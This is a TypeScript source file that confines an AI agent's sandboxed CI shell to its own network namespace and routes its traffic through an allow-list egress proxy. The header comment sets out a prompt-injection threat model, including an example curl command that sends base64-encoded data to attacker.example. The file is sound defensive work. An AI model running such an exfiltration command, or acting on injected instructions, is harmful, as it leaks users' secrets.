/**
 * Network policy for the agent's sandboxed shell (SEC-06).
 *
 * THE PROBLEM. Anything the agent can read it can send: a prompt-injected agent
 * that has read `variables.tf` runs `curl https://attacker.example/?d=<base64>`.
 * The sandbox's mount and PID namespaces do not touch the network.
 *
 * THE POLICY. In CI the shell (and the lifecycle hooks, which run in the same
 * sandbox) is started in its OWN network namespace, which has no interface but
 * a loopback. The one route out is a CONNECT proxy the engine runs outside the
 * sandbox (`shellEgressProxy.ts`) that tunnels only to allow-listed hostnames.
 * Inside the namespace a tiny relay turns a loopback TCP port into a connection
 * to that proxy's unix socket, and `HTTPS_PROXY` points the tools at it. A
 * filesystem socket is how the proxy crosses the namespace boundary, because it
 * does not depend on a veth pair, routing or root-owned firewall state.
 *
 * The allow-list is the defaults below plus `shell_network_allow` from
 * `.infraweaver.yml`; on a pull request that key is read from the BASE ref (see
 * `baseRefConfig.ts`), so a PR cannot allow-list the host it wants to send to.
 *
 * FAIL CLOSED. When the runner cannot give the shell its own network namespace
 * the shell refuses to run, unless the repo sets `shell_network: open`, which is
 * the one explicit opt-out and runs the shell with the host network.
 */
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { CONFIG_FILE } from "#app/brand";
import {
  displayHost,
  type EgressProxy,
  type RefusalReason,
  type RefusedHost,
  startEgressProxy,
} from "#app/mcp/shellEgressProxy";
import { defaultShellNetworkPolicy, type ShellNetworkPolicy } from "#app/mcp/shellNetworkPolicy";
import { readTempDir } from "#app/utils/env";
import { log } from "#app/utils/log";
import { tableCell } from "#app/utils/markdownTable";

let policy: ShellNetworkPolicy = defaultShellNetworkPolicy();
let announced = false;

/** set the policy for this run. Called once, when the payload is resolved. */
export function configureShellNetwork(next: ShellNetworkPolicy): void {
  policy = { mode: next.mode, hosts: [...next.hosts] };
  announced = false;
}

export function shellNetworkPolicy(): ShellNetworkPolicy {
  return policy;
}

// ─── inside the namespace ───────────────────────────────────────────────────

/** the loopback port the relay listens on inside a shell's own namespace. Each namespace has its own, so it cannot collide. */
export const SANDBOX_PROXY_PORT = 3128;

/**
 * The relay: a loopback TCP port in the namespace piped to the proxy's unix
 * socket. Plain JS run with the engine's own node (`node -e`); argv is the port
 * and the socket path. It forwards bytes and decides nothing.
 */
export const RELAY_SOURCE =
  'const net=require("node:net");const[port,sock]=process.argv.slice(1);' +
  "net.createServer((c)=>{const u=net.connect(sock);const d=()=>{c.destroy();u.destroy()};" +
  'c.on("error",d);u.on("error",d);c.on("close",d);u.on("close",d);c.pipe(u);u.pipe(c)})' +
  '.listen(Number(port),"127.0.0.1");';

/** the exit status the namespace startup uses when the relay never came up. */
const NETNS_STARTUP_FAILED = 97;

function quote(s: string): string {
  return `'${s.replace(/'/g, "'\\''")}'`;
}

/**
 * Bash that runs inside the new namespace, before the user's command: bring the
 * loopback up, start the relay (as the unprivileged user when `dropArgs` are
 * given, so a root process never runs a binary the user can write), and wait
 * until it accepts a connection. A relay that does not come up exits the shell
 * with {@link NETNS_STARTUP_FAILED} rather than leaving a shell with no network
 * and no explanation.
 */
export function netnsStartupScript(opts: {
  socketPath: string;
  nodePath: string;
  dropArgs?: readonly string[];
}): string {
  const drop = opts.dropArgs ? `setpriv ${opts.dropArgs.join(" ")} ` : "";
  return [
    "ip link set lo up 2>/dev/null || ifconfig lo up 2>/dev/null;",
    `${drop}${quote(opts.nodePath)} -e ${quote(RELAY_SOURCE)} ${SANDBOX_PROXY_PORT} ${quote(opts.socketPath)} >/dev/null 2>&1 &`,
    "ready=0;",
    `for _ in {1..50}; do if (exec 3<>/dev/tcp/127.0.0.1/${SANDBOX_PROXY_PORT}) 2>/dev/null; then ready=1; break; fi; sleep 0.1; done;`,
    `[ "$ready" = 1 ] || { echo "infraweaver: the shell's network relay did not start" >&2; exit ${NETNS_STARTUP_FAILED}; };`,
  ].join(" ");
}

/** the proxy variables the shell's tools read, pointed at the relay. */
export function shellProxyEnv(): Record<string, string> {
  const url = `http://127.0.0.1:${SANDBOX_PROXY_PORT}`;
  const noProxy = "localhost,127.0.0.1,::1";
  return {
    HTTP_PROXY: url,
    HTTPS_PROXY: url,
    http_proxy: url,
    https_proxy: url,
    NO_PROXY: noProxy,
    no_proxy: noProxy,
    // node 24+ fetch ignores the variables above unless asked.
    NODE_USE_ENV_PROXY: "1",
  };
}

// ─── outside the namespace: the proxy ───────────────────────────────────────

let proxy: Promise<EgressProxy> | undefined;
let started: EgressProxy | undefined;
let proxyDir: string | undefined;
let unavailable: string | undefined;

/** a short, owner-only directory for the socket; unix socket paths top out near 108 bytes. */
function socketDir(): string {
  const base = readTempDir() ?? tmpdir();
  const dir = mkdtempSync(join(base, "egress-"));
  if (join(dir, "proxy.sock").length <= 100) return dir;
  rmSync(dir, { recursive: true, force: true });
  return mkdtempSync(join(tmpdir(), "iw-egress-"));
}

/**
 * The directory the proxy's socket lives in, made on first ask and kept for the run. A
 * command that has no route (see `runSandboxed`) gets it covered with an empty filesystem:
 * a unix socket crosses network namespaces, so the proxy would otherwise be a way out for
 * it. Made before any sandboxed command starts, whether or not the proxy ever does, so
 * every command can be given the cover and none can find the socket when it appears later.
 */
export function egressSocketDir(): string {
  if (proxyDir !== undefined) return proxyDir;
  const dir = socketDir();
  proxyDir = dir;
  process.once("exit", () => {
    try {
      rmSync(dir, { recursive: true, force: true });
    } catch {
      // best effort: the temp dir cleanup at the run's end covers it as well.
    }
  });
  return dir;
}

/** Start the proxy once for the run (idempotent) and return it. */
export function ensureEgressProxy(): Promise<EgressProxy> {
  proxy ??= (async () => {
    const dir = egressSocketDir();
    const hosts = policy.hosts;
    const refusedOnce = new Set<string>();
    const instance = await startEgressProxy({
      socketPath: join(dir, "proxy.sock"),
      hosts,
      onRefused: (verdict) => {
        // once per host and reason: a retrying installer would otherwise fill the log.
        const key = `${verdict.host}\u0000${verdict.reason}`;
        if (refusedOnce.has(key)) return;
        refusedOnce.add(key);
        log.warning(
          `» shell network: refused ${displayHost(verdict.host)} (${verdict.reason}). If the run needs it, add the host under shell_network_allow in ${CONFIG_FILE} on the base branch`,
        );
      },
    });
    started = instance;
    log.info(
      `» shell network: the shell runs in its own network namespace; ${hosts.length} allow-listed hosts, everything else is refused`,
    );
    return instance;
  })();
  return proxy;
}

/** the proxy's socket, when it is up. The sync spawn path needs it already started. */
export function egressSocketPath(): string | undefined {
  return started?.socketPath;
}

/** warn once that the restriction is off, because the repo asked for that. */
export function announceOpenShellNetwork(): void {
  if (announced) return;
  announced = true;
  log.warning(
    `» shell network: ${CONFIG_FILE} sets shell_network: open, so the sandboxed shell has unrestricted network access and anything it can read can be sent out of the run`,
  );
}

/** record why the shell was refused, for the run summary. */
export function noteShellNetworkUnavailable(reason: string): void {
  unavailable = reason;
}

/** test seam: forget the proxy, the policy and every record. */
export async function resetShellNetwork(): Promise<void> {
  const running = started;
  proxy = undefined;
  started = undefined;
  unavailable = undefined;
  announced = false;
  policy = defaultShellNetworkPolicy();
  if (running) await running.close();
  if (proxyDir) rmSync(proxyDir, { recursive: true, force: true });
  proxyDir = undefined;
}

// ─── the run summary ────────────────────────────────────────────────────────

const REASON_TEXT: Record<RefusalReason, string> = {
  "not-allowed": "not on the allow-list",
  "ip-literal": "an IP address",
  "bad-port": "not port 443",
  "bad-target": "not a plain hostname",
  "private-address": "resolves to a non-public address",
  "dns-failed": "did not resolve",
  "plain-http": "plain http",
};

/** the table the summary shows; exported so the shape is testable without a proxy. */
export function renderShellNetworkSummary(
  refused: readonly RefusedHost[],
  note: string | undefined,
): string | undefined {
  const lines: string[] = [];
  if (note) {
    lines.push("### Shell network", "", note);
  }
  if (refused.length > 0) {
    if (lines.length === 0) lines.push("### Shell network", "");
    else lines.push("");
    lines.push(
      "The agent's shell reaches only an allow-list of hosts, and these were refused:",
      "",
      "| Host | Requests | Why |",
      "| --- | ---: | --- |",
    );
    for (const entry of refused.slice(0, 25)) {
      lines.push(
        `| \`${tableCell(entry.host)}\` | ${entry.count} | ${tableCell(REASON_TEXT[entry.reason])} |`,
      );
    }
    if (refused.length > 25) lines.push(`| … | | ${refused.length - 25} more |`);
    lines.push(
      "",
      `To let the shell reach a host, add it to \`shell_network_allow\` in \`${CONFIG_FILE}\` on the base branch: a hostname or \`*.example.com\`, port 443 only. Ports, IP addresses and plain http are never allowed.`,
    );
  }
  return lines.length > 0 ? lines.join("\n") : undefined;
}

/** the run summary's shell-network section, or undefined when there is nothing to say. */
export function shellNetworkSummary(): string | undefined {
  return renderShellNetworkSummary(started?.refused() ?? [], unavailable);
}
